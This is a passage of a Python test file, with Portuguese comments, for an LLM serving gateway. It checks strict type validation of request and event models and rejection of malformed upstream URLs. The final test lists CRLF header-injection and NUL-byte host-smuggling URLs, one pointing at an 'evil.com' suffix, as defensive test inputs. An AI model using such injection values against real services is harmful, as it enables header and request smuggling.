    ok_req = ServingStreamRequest(
        tenant_id="t-f01",
        model="qwen2.5",
        prompt="teste",
        max_context_tokens=512,
        max_tokens=64,
        temperature=0.5,
        timeout_seconds=15.0,
    )
    assert ok_req.max_tokens == 64


def test_contracts_strict_mode_rejects_implicit_coercions_and_non_finite_floats() -> None:
    """Garante strict=True e allow_inf_nan=False em todos os modelos Pydantic de contracts.py."""
    import inspect

    from arkhe_serving_gateway import contracts as contracts_mod
    from pydantic import BaseModel, ValidationError

    # 1) Guarda de regressão: todos os modelos BaseModel definidos em contracts.py devem manter strict=True e allow_inf_nan=False.
    contract_models = [
        cls
        for _, cls in inspect.getmembers(contracts_mod, inspect.isclass)
        if issubclass(cls, BaseModel)
        and cls is not BaseModel
        and cls.__module__ == contracts_mod.__name__
    ]
    assert len(contract_models) >= 20
    for model_cls in contract_models:
        assert model_cls.model_config.get("strict") is True, (
            f"{model_cls.__name__} perdeu strict=True em model_config"
        )
        assert model_cls.model_config.get("allow_inf_nan") is False, (
            f"{model_cls.__name__} perdeu allow_inf_nan=False em model_config"
        )

    # 2) Coerções implícitas e floats não finitos rejeitados em ServingStreamRequest.
    invalid_request_cases: list[dict[str, Any]] = [
        {"max_tokens": "16"},
        {"max_tokens": True},
        {"max_tokens": 16.0},
        {"max_context_tokens": "4096"},
        {"temperature": "0.5"},
        {"temperature": True},
        {"temperature": float("nan")},
        {"temperature": float("inf")},
        {"temperature": float("-inf")},
        {"timeout_seconds": float("nan")},
        {"timeout_seconds": float("inf")},
        {"buffer_until_verified": "true"},
        {"buffer_until_verified": 1},
        {"tenant_id": 123},
        {"backend": 123},
        {"backend": b"vllm"},
    ]
    for overrides in invalid_request_cases:
        payload: dict[str, Any] = {
            "tenant_id": "tenant-strict",
            "model": "qwen2.5-7b",
            "prompt": "Olá",
            **overrides,
        }
        with pytest.raises(ValidationError):
            ServingStreamRequest(**payload)

    # 3) Coerções implícitas e floats não finitos rejeitados em StreamEvent.
    invalid_event_cases: list[dict[str, Any]] = [
        {"event": "token", "sequence": 0},
        {"event": StreamEventType.TOKEN, "sequence": "0"},
        {"event": StreamEventType.TOKEN, "sequence": True},
        {"event": StreamEventType.DONE, "sequence": 1, "ttft_ms": "12.5"},
        {"event": StreamEventType.DONE, "sequence": 1, "ttft_ms": float("nan")},
        {"event": StreamEventType.DONE, "sequence": 1, "ttft_ms": float("inf")},
        {"event": StreamEventType.DONE, "sequence": 1, "tpot_ms": float("-inf")},
        {"event": StreamEventType.TOKEN, "sequence": 0, "fail_closed": "true"},
    ]
    for kwargs in invalid_event_cases:
        with pytest.raises(ValidationError):
            StreamEvent(**kwargs)

    # 4) Endpoint HTTP POST /v1/serving/stream rejeita coerções implícitas no fio JSON (422).
    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/v1/chat/completions":
            return httpx.Response(
                200,
                content=_vllm_sse_bytes(["ok"]),
                headers={"content-type": "text/event-stream"},
            )
        return httpx.Response(404)

    mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    app = create_serving_gateway_app(
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            api_bearer_token="segredo-strict-http",
        ),
        upstream_client=mock_client,
        verifier=ArkheNativeCitationVerifier(),
    )
    headers = {"Authorization": "Bearer segredo-strict-http"}
    with TestClient(app) as client:
        for bad_override in (
            {"max_tokens": "16"},
            {"max_tokens": True},
            {"max_tokens": 16.0},
            {"temperature": "0.2"},
            {"buffer_until_verified": "true"},
            {"buffer_until_verified": 1},
        ):
            resp = client.post(
                "/v1/serving/stream",
                headers=headers,
                json={
                    "tenant_id": "tenant-strict",
                    "model": "qwen2.5-7b",
                    "backend": "vllm",
                    "prompt": "Teste strict",
                    **bad_override,
                },
            )
            assert resp.status_code == 422, (
                f"Esperado 422 para {bad_override!r}, obtido {resp.status_code}"
            )

        # Requisição JSON válida com backend string e tipos exatos permanece aceita.
        ok_resp = client.post(
            "/v1/serving/stream",
            headers=headers,
            json={
                "tenant_id": "tenant-strict",
                "model": "qwen2.5-7b",
                "backend": "vllm",
                "prompt": "Teste válido",
                "max_tokens": 16,
                "temperature": 0,
                "buffer_until_verified": False,
            },
        )
        assert ok_resp.status_code == 200

    asyncio.run(mock_client.aclose())


def test_validate_upstream_url_rejects_control_characters_crlf_and_nul() -> None:
    """Rejeita fail-closed caracteres de controle ASCII (CR, LF, NUL, TAB, DEL) em validate_upstream_url."""
    malicious_urls = [
        "http://vllm.local\r\nX-Injected: 1",
        "https://vllm.local/v1\r\n",
        "\r\nhttps://vllm.local",
        "http://vllm.local\n/path",
        "http://vllm.local\r/path",
        "http://vllm.local\x00.evil.com",
        "http://vllm.local/path\x00",
        "http://vllm.local/path\tfoo",
        "http://vllm.local/path\x1f",
        "http://vllm.local/path\x7f",
    ]
    for bad_url in malicious_urls:
        with pytest.raises(ValueError, match="FAIL_CLOSED.*caracteres de controle"):
            validate_upstream_url(bad_url)

    # URL legítima com espaços laterais simples (0x20) continua válida e normalizada.
    assert validate_upstream_url("  https://vllm.example.com/  ") == "https://vllm.example.com"
